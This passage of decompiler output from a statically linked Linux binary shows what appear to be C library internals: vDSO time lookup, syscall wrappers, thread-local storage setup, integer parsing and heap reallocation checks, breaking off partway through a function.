undefined8 FUN_00409c60(undefined4 param_1,undefined8 param_2)

{
  code *pcVar1;
  code *UNRECOVERED_JUMPTABLE;
  undefined8 uVar2;
  
  UNRECOVERED_JUMPTABLE = (code *)FUN_0040a9e0("LINUX_2.6","__vdso_clock_gettime");
  LOCK();
  pcVar1 = UNRECOVERED_JUMPTABLE;
  if ((code *)PTR_FUN_0040e070 != FUN_00409c60) {
    pcVar1 = (code *)PTR_FUN_0040e070;
  }
  PTR_FUN_0040e070 = pcVar1;
  UNLOCK();
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return 0xffffffda;
  }
  uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,param_2);
  return uVar2;
}

// ---- FUN_00409cc0 @ 00409cc0 ----
undefined8 FUN_00409cc0(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  undefined8 uVar2;
  
  if (PTR_FUN_0040e070 != (undefined *)0x0) {
    iVar1 = (*(code *)PTR_FUN_0040e070)();
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == -0x16) {
      uVar2 = FUN_00406ca0(0xffffffffffffffea);
      return uVar2;
    }
  }
  syscall();
  uVar2 = FUN_00406ca0(0xe4,param_2);
  return uVar2;
}

// ---- FUN_00409d50 @ 00409d50 ----

void FUN_00409d50(undefined8 *param_1)

{
  long in_FS_OFFSET;
  undefined8 local_28 [3];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00409cc0(0,local_28);
  if (param_1 != (undefined8 *)0x0) {
    *param_1 = local_28[0];
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_00409da0 @ 00409da0 ----

undefined4 FUN_00409da0(undefined4 param_1)

{
  return param_1;
}

// ---- FUN_00409db0 @ 00409db0 ----

void FUN_00409db0(void)

{
  int iVar1;
  
  iVar1 = FUN_00409da0();
  iVar1 = thunk_FUN_00409aa0(3,(long)iVar1,0,0,0,0,0);
  if (iVar1 == -4) {
    iVar1 = 0;
  }
  FUN_00406ca0((long)iVar1);
  return;
}

// ---- FUN_00409e00 @ 00409e00 ----

undefined8 FUN_00409e00(void)

{
  syscall();
  return 0x27;
}

// ---- FUN_00409e10 @ 00409e10 ----

undefined8 FUN_00409e10(void)

{
  syscall();
  return 0x6e;
}

// ---- FUN_00409e20 @ 00409e20 ----

void FUN_00409e20(int param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00409aa0(0,(long)param_1,param_2,param_3,0,0,0);
  FUN_00406ca0(uVar1);
  return;
}

// ---- FUN_00409e50 @ 00409e50 ----
void FUN_00409e50(undefined8 param_1,undefined1 *param_2,long param_3)

{
  undefined4 uVar1;
  long in_FS_OFFSET;
  undefined1 local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_3 == 0) {
    param_2 = &local_11;
  }
  syscall();
  uVar1 = 0x59;
  if (param_2 == &local_11) {
    uVar1 = 0;
  }
  FUN_00406ca0(uVar1);
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004069b0();
  }
  return;
}

// ---- FUN_00409ec0 @ 00409ec0 ----

void FUN_00409ec0(void)

{
  syscall();
  FUN_00406ca0(0x70);
  return;
}

// ---- FUN_00409ee0 @ 00409ee0 ----

ulong FUN_00409ee0(ulong param_1)

{
  int iVar1;
  ulong uVar2;
  long in_FS_OFFSET;
  ulong local_28 [3];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_28[0] = param_1 & 0xffffffff;
  local_28[1] = 0;
  iVar1 = FUN_0040b9e0(local_28,local_28);
  uVar2 = local_28[0] & 0xffffffff;
  if (iVar1 == 0) {
    uVar2 = 0;
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_004069b0();
}

// ---- FUN_00409f40 @ 00409f40 ----

void FUN_00409f40(int param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00409aa0(1,(long)param_1,param_2,param_3,0,0,0);
  FUN_00406ca0(uVar1);
  return;
}

// ---- FUN_00409f80 @ 00409f80 ----

ulong FUN_00409f80(undefined8 *param_1)

{
  long *plVar1;
  long *plVar2;
  ulong uVar3;
  
  uVar3 = -DAT_0040e120 & (long)param_1 + DAT_0040e118 + -200;
  if (DAT_0040e110 != (long *)0x0) {
    plVar1 = DAT_0040e110;
    plVar2 = param_1 + 1;
    do {
      *plVar2 = uVar3 - plVar1[5];
      FUN_0040986d(uVar3 - plVar1[5],plVar1[1],plVar1[2]);
      plVar1 = (long *)*plVar1;
      plVar2 = plVar2 + 1;
    } while (plVar1 != (long *)0x0);
  }
  *param_1 = DAT_0040e128;
  *(undefined8 **)(uVar3 + 8) = param_1;
  return uVar3;
}

// ---- FUN_0040a010 @ 0040a010 ----
void FUN_0040a010(long param_1)

{
  undefined8 uVar1;
  int iVar2;
  int *piVar3;
  long lVar4;
  ulong uVar5;
  long lVar6;
  undefined *puVar7;
  int *in_R8;
  int *piVar8;
  ulong in_R9;
  
  lVar4 = *(long *)(param_1 + 0x28);
  if (lVar4 != 0) {
    lVar6 = 0;
    piVar3 = *(int **)(param_1 + 0x18);
    piVar8 = (int *)0x0;
    do {
      while (iVar2 = *piVar3, in_R8 = piVar8, iVar2 == 6) {
        lVar6 = (long)*(int **)(param_1 + 0x18) - *(long *)(piVar3 + 4);
        piVar3 = (int *)((long)piVar3 + *(long *)(param_1 + 0x20));
        lVar4 = lVar4 + -1;
        if (lVar4 == 0) goto LAB_0040a07c;
      }
      if (((iVar2 != 2) && (in_R8 = piVar3, iVar2 != 7)) && (in_R8 = piVar8, iVar2 == 0x6474e551)) {
        uVar5 = *(ulong *)(piVar3 + 10);
        in_R9 = (ulong)DAT_0040e078;
        if (in_R9 < uVar5) {
          in_R9 = 0x800000;
          if (0x800000 < uVar5) {
            uVar5 = 0x800000;
          }
          DAT_0040e078 = (uint)uVar5;
        }
      }
      piVar3 = (int *)((long)piVar3 + *(long *)(param_1 + 0x20));
      lVar4 = lVar4 + -1;
      piVar8 = in_R8;
    } while (lVar4 != 0);
LAB_0040a07c:
    if (in_R8 != (int *)0x0) {
      _DAT_0040e590 = *(undefined8 *)(in_R8 + 8);
      DAT_0040e588 = lVar6 + *(long *)(in_R8 + 4);
      DAT_0040e598 = *(long *)(in_R8 + 10);
      DAT_0040e5a0 = *(ulong *)(in_R8 + 0xc);
      DAT_0040e128 = 1;
      DAT_0040e110 = &DAT_0040e580;
    }
  }
  uVar5 = DAT_0040e5a0 - 1;
  DAT_0040e598 = (-(DAT_0040e588 + DAT_0040e598) & uVar5) + DAT_0040e598;
  lVar4 = DAT_0040e5a0 + 0xdf;
  if (DAT_0040e5a0 < 8) {
    DAT_0040e5a0 = 8;
    lVar4 = 0xe7;
  }
  puVar7 = &DAT_0040e5c0;
  DAT_0040e118 = DAT_0040e598 + lVar4 & 0xfffffffffffffff8;
  if (0x150 < DAT_0040e118) {
    in_R9 = 0;
    in_R8 = (int *)0xffffffffffffffff;
    lVar4 = 3;
    syscall();
    puVar7 = (undefined *)0x9;
  }
  DAT_0040e120 = DAT_0040e5a0;
  _DAT_0040e5a8 = DAT_0040e598;
  lVar4 = FUN_00409f80(puVar7,DAT_0040e118,lVar4,uVar5,in_R8,in_R9);
  *(long *)lVar4 = lVar4;
  iVar2 = FUN_0040b9c9(lVar4);
  if (-1 < iVar2) {
    if (iVar2 == 0) {
      DAT_0040e100 = 1;
    }
    *(undefined4 *)(lVar4 + 0x38) = 2;
    syscall();
    *(undefined4 *)(lVar4 + 0x30) = 0xda;
    *(undefined **)(lVar4 + 0xa8) = &DAT_0040e138;
    *(long *)(lVar4 + 0x88) = lVar4 + 0x88;
    uVar1 = DAT_0040e0d0;
    *(long *)(lVar4 + 0x10) = lVar4;
    *(long *)(lVar4 + 0x18) = lVar4;
    *(undefined8 *)(lVar4 + 0x20) = uVar1;
    return;
  }
  do {
  } while( true );
}

// ---- FUN_0040a250 @ 0040a250 ----

void FUN_0040a250(void)

{
  syscall();
  do {
    syscall();
  } while( true );
}

// ---- FUN_0040a280 @ 0040a280 ----

ulong FUN_0040a280(long param_1,uint param_2,int param_3,ulong param_4)

{
  byte bVar1;
  byte *pbVar2;
  undefined1 auVar3 [16];
  uint uVar4;
  int iVar5;
  long lVar6;
  ulong uVar7;
  ulong uVar8;
  undefined4 *puVar9;
  byte bVar10;
  ulong uVar11;
  ulong uVar12;
  uint uVar13;
  uint uVar14;
  ulong uVar15;
  int iVar16;
  
  if ((0x24 < param_2) || (param_2 == 1)) goto LAB_0040a3d9;
  do {
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040a910(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
  } while ((uVar4 - 9 < 5) || (uVar4 == 0x20));
  iVar16 = 0;
  if ((uVar4 - 0x2b & 0xfffffffd) == 0) {
    pbVar2 = *(byte **)(param_1 + 8);
    iVar16 = -(uint)(uVar4 == 0x2d);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040a910(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
  }
  if ((param_2 & 0xffffffef) == 0) {
    if (uVar4 != 0x30) {
      bVar10 = (&DAT_0040c321)[(int)uVar4];
      if (param_2 == 0) {
        if (bVar10 < 10) goto LAB_0040a351;
      }
      else if (bVar10 < 0x10) goto LAB_0040a48a;
LAB_0040a3c0:
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      FUN_0040a8d0(param_1,0);
LAB_0040a3d9:
      puVar9 = (undefined4 *)FUN_004069c0();
      *puVar9 = 0x16;
      return 0;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040a910(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
    if ((uVar4 | 0x20) != 0x78) {
      uVar7 = (ulong)(byte)(&DAT_0040c321)[(int)uVar4];
      if (param_2 == 0) {
        bVar10 = 3;
        param_2 = 8;
      }
      else {
        bVar10 = 4;
        param_2 = 0x10;
      }
      if ((byte)(&DAT_0040c321)[(int)uVar4] < param_2) goto LAB_0040a495;
LAB_0040a5b5:
      uVar12 = 0;
      goto LAB_0040a5c0;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040a910(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
    bVar10 = (&DAT_0040c321)[(int)uVar4];
    if (0xf < bVar10) {
      if (*(long *)(param_1 + 0xc0) < 0) {
        if (param_3 != 0) {
          return 0;
        }
      }
      else {
        if (param_3 != 0) {
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -2;
          return 0;
        }
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      FUN_0040a8d0(param_1,0);
      return 0;
    }
LAB_0040a48a:
    uVar7 = (ulong)bVar10;
    bVar10 = 4;
    param_2 = 0x10;
LAB_0040a495:
    uVar12 = 0;
    do {
      pbVar2 = *(byte **)(param_1 + 8);
      uVar4 = (int)uVar12 << (bVar10 & 0x1f) | (uint)uVar7;
      uVar12 = (ulong)uVar4;
      if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
        uVar13 = FUN_0040a910(param_1);
      }
      else {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar13 = (uint)*pbVar2;
      }
      lVar6 = (long)(int)uVar13;
      bVar1 = (&DAT_0040c321)[lVar6];
      uVar7 = (ulong)bVar1;
    } while ((bVar1 < param_2) && (uVar4 < 0x8000000));
    if (bVar1 < param_2) {
      do {
        if (0xffffffffffffffffU >> (bVar10 & 0x3f) < uVar12) {
          uVar4 = (uint)(byte)(&DAT_0040c321)[lVar6];
          goto LAB_0040a6dc;
        }
        pbVar2 = *(byte **)(param_1 + 8);
        uVar12 = uVar12 << (bVar10 & 0x3f) | uVar7;
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          uVar4 = FUN_0040a910(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar4 = (uint)*pbVar2;
        }
        lVar6 = (long)(int)uVar4;
        uVar7 = (ulong)(byte)(&DAT_0040c321)[lVar6];
      } while ((byte)(&DAT_0040c321)[lVar6] < param_2);
    }
  }
  else {
    uVar7 = (ulong)(byte)(&DAT_0040c321)[(int)uVar4];
    if (param_2 <= (byte)(&DAT_0040c321)[(int)uVar4]) goto LAB_0040a3c0;
    if (param_2 == 10) {
LAB_0040a351:
      if (9 < uVar4 - 0x30) goto LAB_0040a5b5;
      uVar12 = 0;
      do {
        uVar13 = (uVar4 - 0x30) + (int)uVar12 * 10;
        uVar12 = (ulong)uVar13;
        pbVar2 = *(byte **)(param_1 + 8);
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          uVar4 = FUN_0040a910(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar4 = (uint)*pbVar2;
        }
        uVar14 = uVar4 - 0x30;
      } while ((uVar14 < 10) && (uVar13 < 0x19999999));
      uVar7 = uVar12;
      if (uVar14 < 10) {
        do {
          uVar12 = (long)(int)uVar14 + uVar7 * 10;
          if (CARRY8((long)(int)uVar14,uVar7 * 10)) goto LAB_0040a6cf;
          pbVar2 = *(byte **)(param_1 + 8);
          if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
            uVar4 = FUN_0040a910(param_1);
          }
          else {
            *(byte **)(param_1 + 8) = pbVar2 + 1;
            uVar4 = (uint)*pbVar2;
          }
          uVar14 = uVar4 - 0x30;
          if (9 < uVar14) goto LAB_0040a5c0;
          uVar7 = uVar12;
        } while (uVar12 < 0x199999999999999a);
        if (uVar14 < 10) {
LAB_0040a6cf:
          param_2 = 10;
          uVar4 = (uint)(byte)(&DAT_0040c321)[(int)uVar4];
          uVar12 = uVar7;
LAB_0040a6dc:
          if (uVar4 < param_2) {
            do {
              while (pbVar2 = *(byte **)(param_1 + 8), pbVar2 != *(byte **)(param_1 + 0xb8)) {
                *(byte **)(param_1 + 8) = pbVar2 + 1;
                if (param_2 <= (byte)(&DAT_0040c321)[(int)(uint)*pbVar2]) goto LAB_0040a740;
              }
              iVar5 = FUN_0040a910(param_1);
            } while ((byte)(&DAT_0040c321)[iVar5] < param_2);
LAB_0040a740:
            puVar9 = (undefined4 *)FUN_004069c0();
            *puVar9 = 0x22;
            if ((param_4 & 1) == 0) {
              if (-1 < *(long *)(param_1 + 0xc0)) {
                *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
              }
              if (iVar16 != 0) {
                return -param_4;
              }
              goto LAB_0040a7f8;
            }
            if (*(long *)(param_1 + 0xc0) < 0) {
              return param_4;
            }
            *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
            iVar16 = 0;
            uVar12 = param_4;
            goto LAB_0040a76c;
          }
        }
      }
    }
    else {
      uVar12 = 0;
      if ((param_2 - 1 & param_2) == 0) {
        bVar10 = (&DAT_0040c2f8)[param_2 * 0x17 >> 5 & 7];
        goto LAB_0040a495;
      }
      do {
        pbVar2 = *(byte **)(param_1 + 8);
        uVar4 = (int)uVar12 * param_2 + (int)uVar7;
        uVar12 = (ulong)uVar4;
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          iVar5 = FUN_0040a910(param_1);
          uVar15 = (ulong)iVar5;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar15 = (ulong)*pbVar2;
        }
        uVar7 = (ulong)(byte)(&DAT_0040c321)[uVar15];
        uVar13 = (uint)(byte)(&DAT_0040c321)[uVar15];
      } while ((uVar13 < param_2) && (uVar4 < 0x71c71c7));
      while (uVar13 < param_2) {
        auVar3._8_8_ = 0;
        auVar3._0_8_ = uVar12;
        uVar8 = SUB168(ZEXT416(param_2) * auVar3,0);
        if ((SUB168(ZEXT416(param_2) * auVar3,8) != 0) ||
           (uVar11 = uVar7 + uVar8, CARRY8(uVar7,uVar8))) {
          uVar4 = (uint)(byte)(&DAT_0040c321)[uVar15];
          goto LAB_0040a6dc;
        }
        pbVar2 = *(byte **)(param_1 + 8);
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          iVar5 = FUN_0040a910(param_1);
          uVar15 = (ulong)iVar5;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar15 = (ulong)*pbVar2;
        }
        uVar7 = (ulong)(byte)(&DAT_0040c321)[uVar15];
        uVar12 = uVar11;
        uVar13 = (uint)(byte)(&DAT_0040c321)[uVar15];
      }
    }
  }
LAB_0040a5c0:
  if (-1 < *(long *)(param_1 + 0xc0)) {
    *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
  }
  if (uVar12 < param_4) {
    return (uVar12 ^ (long)iVar16) - (long)iVar16;
  }
  if ((param_4 & 1) == 0) {
    if (iVar16 == 0) {
      puVar9 = (undefined4 *)FUN_004069c0();
LAB_0040a7f8:
      *puVar9 = 0x22;
      return param_4 - 1;
    }
    iVar16 = -1;
  }
  if (param_4 < uVar12) {
    puVar9 = (undefined4 *)FUN_004069c0();
    *puVar9 = 0x22;
    return param_4;
  }
LAB_0040a76c:
  return (uVar12 ^ (long)iVar16) - (long)iVar16;
}

// ---- FUN_0040a8d0 @ 0040a8d0 ----

void FUN_0040a8d0(long param_1,long param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = *(long *)(param_1 + 8);
  *(long *)(param_1 + 0xc0) = param_2;
  *(long *)(param_1 + 200) = *(long *)(param_1 + 0x58) - lVar1;
  lVar2 = *(long *)(param_1 + 0x10);
  if ((param_2 != 0) && (param_2 < lVar2 - lVar1)) {
    lVar2 = lVar1 + param_2;
  }
  *(long *)(param_1 + 0xb8) = lVar2;
  return;
}

// ---- FUN_0040a910 @ 0040a910 ----

undefined8 FUN_0040a910(long param_1)

{
  undefined8 uVar1;
  ulong uVar2;
  ulong uVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  
  uVar3 = *(ulong *)(param_1 + 8);
  uVar2 = *(ulong *)(param_1 + 0x58);
  lVar4 = (uVar3 - uVar2) + *(long *)(param_1 + 200);
  if ((*(long *)(param_1 + 0xc0) == 0) || (lVar4 < *(long *)(param_1 + 0xc0))) {
    uVar1 = FUN_0040b670(param_1);
    uVar3 = *(ulong *)(param_1 + 8);
    uVar2 = *(ulong *)(param_1 + 0x58);
    if (-1 < (int)uVar1) {
      lVar6 = *(long *)(param_1 + 0x10);
      if ((*(long *)(param_1 + 0xc0) != 0) &&
         (lVar5 = *(long *)(param_1 + 0xc0) - (lVar4 + 1), lVar5 < (long)(lVar6 - uVar3))) {
        lVar6 = uVar3 + lVar5;
      }
      *(long *)(param_1 + 0xb8) = lVar6;
      *(ulong *)(param_1 + 200) = (uVar2 - uVar3) + lVar4 + 1;
      if (uVar2 < uVar3) {
        return uVar1;
      }
      *(char *)(uVar3 - 1) = (char)uVar1;
      return uVar1;
    }
  }
  *(ulong *)(param_1 + 0xb8) = uVar3;
  *(undefined8 *)(param_1 + 0xc0) = 0xffffffffffffffff;
  *(ulong *)(param_1 + 200) = (uVar2 - uVar3) + lVar4;
  return 0xffffffff;
}

// ---- FUN_0040a9e0 @ 0040a9e0 ----

long FUN_0040a9e0(undefined8 param_1,undefined8 param_2)

{
  ushort uVar1;
  int iVar2;
  long *plVar3;
  long lVar4;
  long lVar5;
  undefined8 *puVar6;
  uint *puVar7;
  int *piVar8;
  uint *puVar9;
  uint *puVar10;
  long lVar11;
  ulong uVar12;
  uint *puVar13;
  uint *puVar14;
  uint *puVar15;
  uint *puVar16;
  uint *puVar17;
  uint *puVar18;
  uint *puVar19;
  
  lVar4 = *DAT_0040e108;
  if (lVar4 == 0x21) {
    lVar4 = 8;
  }
  else {
    lVar11 = 0;
    do {
      lVar5 = lVar11;
      if (lVar4 == 0) {
        return 0;
      }
      lVar11 = lVar5 + 2;
      lVar4 = DAT_0040e108[lVar11];
    } while (lVar4 != 0x21);
    lVar4 = lVar5 * 8 + 0x18;
  }
  lVar4 = *(long *)((long)DAT_0040e108 + lVar4);
  if (lVar4 != 0) {
    uVar1 = *(ushort *)(lVar4 + 0x38);
    piVar8 = (int *)(*(long *)(lVar4 + 0x20) + lVar4);
    if (uVar1 != 0) {
      lVar11 = -1;
      puVar6 = (undefined8 *)0x0;
      uVar12 = 0;
      do {
        while (*piVar8 == 1) {
          uVar12 = uVar12 + 1;
          lVar11 = (*(long *)(piVar8 + 2) + lVar4) - *(long *)(piVar8 + 4);
          piVar8 = (int *)((long)piVar8 + (ulong)*(ushort *)(lVar4 + 0x36));
          if (uVar12 == uVar1) goto LAB_0040aabe;
        }
        if (*piVar8 == 2) {
          puVar6 = (undefined8 *)(*(long *)(piVar8 + 2) + lVar4);
        }
        uVar12 = uVar12 + 1;
        piVar8 = (int *)((long)piVar8 + (ulong)*(ushort *)(lVar4 + 0x36));
      } while (uVar12 != uVar1);
LAB_0040aabe:
      if (((puVar6 != (undefined8 *)0x0) && (lVar11 != -1)) &&
         (puVar10 = (uint *)*puVar6, puVar10 != (uint *)0x0)) {
        plVar3 = puVar6 + 1;
        puVar7 = (uint *)0x0;
        puVar9 = (uint *)0x0;
        puVar14 = (uint *)0x0;
        puVar16 = (uint *)0x0;
        puVar19 = (uint *)0x0;
LAB_0040ab0f:
        do {
          puVar13 = (uint *)(*plVar3 + lVar11);
          puVar15 = puVar14;
          puVar17 = puVar13;
          puVar18 = puVar19;
          if (puVar10 != (uint *)0x6) {
            puVar17 = puVar16;
            if (puVar10 < (uint *)0x7) {
              puVar18 = puVar13;
              if ((puVar10 != (uint *)0x4) && (puVar18 = puVar19, puVar10 == (uint *)0x5)) {
                puVar9 = puVar13;
              }
            }
            else {
              puVar15 = puVar13;
              if (puVar10 != (uint *)0x6ffffff0) {
                if (puVar10 == (uint *)0x6ffffffc) {
                  puVar7 = puVar13;
                }
                puVar10 = (uint *)plVar3[1];
                plVar3 = plVar3 + 2;
                puVar15 = puVar14;
                if (puVar10 == (uint *)0x0) break;
                goto LAB_0040ab0f;
              }
            }
          }
          puVar10 = (uint *)plVar3[1];
          plVar3 = plVar3 + 2;
          puVar14 = puVar15;
          puVar16 = puVar17;
          puVar19 = puVar18;
        } while (puVar10 != (uint *)0x0);
        if ((puVar9 != (uint *)0x0 && puVar17 != (uint *)0x0) && (puVar18 != (uint *)0x0)) {
          if (puVar7 == (uint *)0x0) {
            puVar15 = puVar10;
          }
          if (puVar18[1] != 0) {
            do {
              if (((((0x27U >> ((byte)puVar17[1] & 0xf) & 1) != 0) &&
                   ((0x406U >> ((byte)puVar17[1] >> 4) & 1) != 0)) &&
                  (*(short *)((long)puVar17 + 6) != 0)) &&
                 (iVar2 = FUN_00409780(param_2,(ulong)*puVar17 + (long)puVar9), iVar2 == 0)) {
                if (puVar15 == (uint *)0x0) {
LAB_0040aca5:
                  return *(long *)(puVar17 + 2) + lVar11;
                }
                puVar14 = puVar7;
                while (((*puVar14 & 0x10000) != 0 ||
                       ((((ushort)puVar14[1] ^ *(ushort *)((long)puVar15 + (long)puVar10 * 2)) &
                        0x7fff) != 0))) {
                  if (puVar14[4] == 0) goto LAB_0040ac20;
                  puVar14 = (uint *)((long)puVar14 + (ulong)puVar14[4]);
                }
                iVar2 = FUN_00409780(param_1,(ulong)*(uint *)((long)puVar14 + (ulong)puVar14[3]) +
                                             (long)puVar9);
                if (iVar2 == 0) goto LAB_0040aca5;
              }
LAB_0040ac20:
              puVar10 = (uint *)((long)puVar10 + 1);
              puVar17 = puVar17 + 6;
            } while (puVar10 < (uint *)(ulong)puVar18[1]);
          }
        }
      }
    }
  }
  return 0;
}

// ---- FUN_0040acd0 @ 0040acd0 ----

ulong FUN_0040acd0(ulong param_1,ulong param_2)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  long lVar4;
  ulong uVar5;
  ulong uVar6;
  undefined4 *puVar7;
  byte bVar8;
  byte bVar9;
  ulong uVar10;
  char cVar11;
  uint uVar12;
  ulong uVar13;
  uint uVar14;
  undefined1 *puVar15;
  int iVar16;
  long lVar17;
  ulong uVar18;
  
  if (param_1 == 0) {
    uVar10 = FUN_004083d0(param_2);
    return uVar10;
  }
  if (0x7fffffffffffeffe < param_2) {
    puVar7 = (undefined4 *)FUN_004069c0();
    *puVar7 = 0xc;
    return 0;
  }
  if ((param_1 & 0xf) != 0) {
    do {
    } while( true );
  }
  uVar10 = (ulong)*(ushort *)(param_1 - 2);
  uVar12 = *(byte *)(param_1 - 3) & 0x1f;
  uVar14 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
      } while( true );
    }
    uVar10 = (ulong)*(int *)(param_1 - 8);
    if (*(int *)(param_1 - 8) < 0x10000) {
      do {
      } while( true );
    }
  }
  iVar3 = (int)uVar10;
  lVar4 = param_1 - (long)(iVar3 << 4);
  uVar6 = *(ulong *)(lVar4 + -0x10);
  if (lVar4 + -0x10 != *(long *)(uVar6 + 0x10)) {
    do {
    } while( true );
  }
  if ((*(byte *)(uVar6 + 0x20) & 0x1f) < uVar14) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar6 + 0x18) >> uVar12 & 1) != 0) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar6 + 0x1c) >> uVar12 & 1) != 0) {
    do {
    } while( true );
  }
  if (*(long *)(uVar6 & 0xfffffffffffff000) != DAT_0040e180) {
    do {
    } while( true );
  }
  uVar12 = *(ushort *)(uVar6 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar12 < 0x30) {
    if (iVar3 < (int)(uVar14 * *(ushort *)(&DAT_0040c280 + (ulong)uVar12 * 2))) {
      do {
      } while( true );
    }
    if ((int)((uVar14 + 1) * (uint)*(ushort *)(&DAT_0040c280 + (ulong)uVar12 * 2)) <= iVar3) {
LAB_0040adcc:
      do {
      } while( true );
    }
    if (0xfff < *(ulong *)(uVar6 + 0x20)) goto LAB_0040add7;
LAB_0040ae40:
    bVar8 = *(byte *)(param_1 - 3);
    bVar9 = bVar8 & 0x1f;
  }
  else {
    if ((~*(ushort *)(uVar6 + 0x20) & 0xfc0) != 0) goto LAB_0040adcc;
    if (*(ulong *)(uVar6 + 0x20) < 0x1000) goto LAB_0040ae40;
LAB_0040add7:
    uVar5 = *(ulong *)(uVar6 + 0x20) & 0xfffffffffffff000;
    if ((uVar5 >> 4) - 1 < uVar10) {
      do {
      } while( true );
    }
    bVar8 = *(byte *)(param_1 - 3);
    bVar9 = bVar8 & 0x1f;
    if ((*(byte *)(uVar6 + 0x20) & 0x1f) == 0) {
      lVar4 = uVar5 - 0x10;
      goto LAB_0040ae64;
    }
  }
  lVar4 = (long)(int)((uint)*(ushort *)
                             (&DAT_0040c280 + (ulong)(*(ushort *)(uVar6 + 0x20) >> 6 & 0x3f) * 2) <<
                     4);
LAB_0040ae64:
  lVar17 = *(long *)(uVar6 + 0x10) + 0x10 + (ulong)bVar9 * lVar4;
  pcVar2 = (char *)(lVar17 + -4 + lVar4);
  if (bVar8 < 0xa0) {
    uVar10 = (ulong)(bVar8 >> 5);
  }
  else {
    if (bVar8 >> 5 != 5) {
      do {
      } while( true );
    }
    uVar10 = (ulong)*(uint *)(pcVar2 + -4);
    if (uVar10 < 5) {
      do {
      } while( true );
    }
    if (pcVar2[-5] != '\0') {
      do {
      } while( true );
    }
  }
  uVar5 = (long)pcVar2 - param_1;
  if (uVar5 < uVar10) {
    do {
    } while( true );
  }
  if (pcVar2[-uVar10] == '\0') {
    if (*pcVar2 != '\0') {
      do {
      } while( true );
    }
    bVar8 = (byte)(*(ushort *)(uVar6 + 0x20) >> 6) & 0x3f;
    uVar13 = 0x1ffeb;
    if (uVar5 < 0x1ffec) {
      uVar13 = uVar5;
    }
    if (uVar13 < param_2) {
      if ((0x1ffeb < param_2) && (0x2f < bVar8)) {
        if ((~*(ushort *)(uVar6 + 0x20) & 0xfc0) != 0) {
          do {
          } while( true );
        }
        lVar4 = *(long *)(uVar6 + 0x10);
        lVar17 = param_1 - lVar17;
        uVar5 = lVar17 + 0x1013 + param_2;
        uVar13 = *(ulong *)(uVar6 + 0x20) & 0xfffffffffffff000;
        uVar18 = uVar5 & 0xfffffffffffff000;
        if (uVar13 != uVar18) {
          lVar4 = FUN_0040b180(lVar4,uVar13,uVar18,1);
        }
        if (lVar4 != -1) {
          *(long *)(uVar6 + 0x10) = lVar4;
          cVar11 = '\0';
          *(ulong *)(uVar6 + 0x20) =
               (ulong)((uint)*(undefined8 *)(uVar6 + 0x20) & 0xfff) | uVar5 & 0xfffffffffffff000;
          uVar10 = lVar4 + 0x10 + lVar17;
          puVar15 = (undefined1 *)(lVar4 + 0x10 + (uVar18 - 0x14));
          *puVar15 = 0;
          iVar3 = ((int)(uVar18 - 0x14) - (int)lVar17) - (int)param_2;
          if (iVar3 != 0) {
            puVar15[-iVar3] = 0;
            if (iVar3 < 5) {
              cVar11 = (char)iVar3 * ' ';
            }
            else {
              *(int *)(puVar15 + -4) = iVar3;
              cVar11 = -0x60;
              puVar15[-5] = 0;
            }
          }
